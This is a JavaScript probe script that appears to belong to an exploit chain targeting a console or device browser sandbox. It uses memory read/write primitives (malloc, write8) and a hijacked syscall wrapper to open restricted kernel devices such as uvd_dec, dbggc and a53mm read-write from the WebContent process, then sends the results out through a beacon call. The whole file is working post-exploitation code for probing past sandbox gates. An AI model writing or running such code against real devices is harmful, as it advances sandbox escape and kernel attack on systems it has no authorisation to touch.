// probe282 — open every untested gated device (O_RDWR) in one run.
// The device audit measured dmem/mp3/gc/zlib/camera but never uvd_*, dbggc,
// a53mm, a53mmsys. uvd_dec's open gate is an app-category check (80873780),
// not the WebContent authid, so it may pass.
const P282_PATHS = [
  '/dev/uvd_dec', '/dev/uvd_enc', '/dev/uvd_bgt',
  '/dev/gc', '/dev/dbggc', '/dev/a53mm', '/dev/a53mmsys', '/dev/mp3',
];

globalThis.POC_ROUNDS = 1;
globalThis.POC_QUIET = false;

let P282_paths = [];

function P282_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function poc_prepare() {
  P282_paths = P282_PATHS.map(P282_str);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const calls = [];
  for (let i = 0; i < P282_paths.length; i++) {
    calls.push({ rax: 5, address: t.syscall_wrapper, args: [P282_paths[i], 2], tag: 'op' + i }); // O_RDWR
  }
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() { return true; }
function poc_finish() {
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  let s = '';
  for (let i = 0; i < P282_PATHS.length; i++) {
    s += `${P282_PATHS[i].replace('/dev/', '')}=${g(1 + i)} `;
  }
  beacon('P282', s);
}
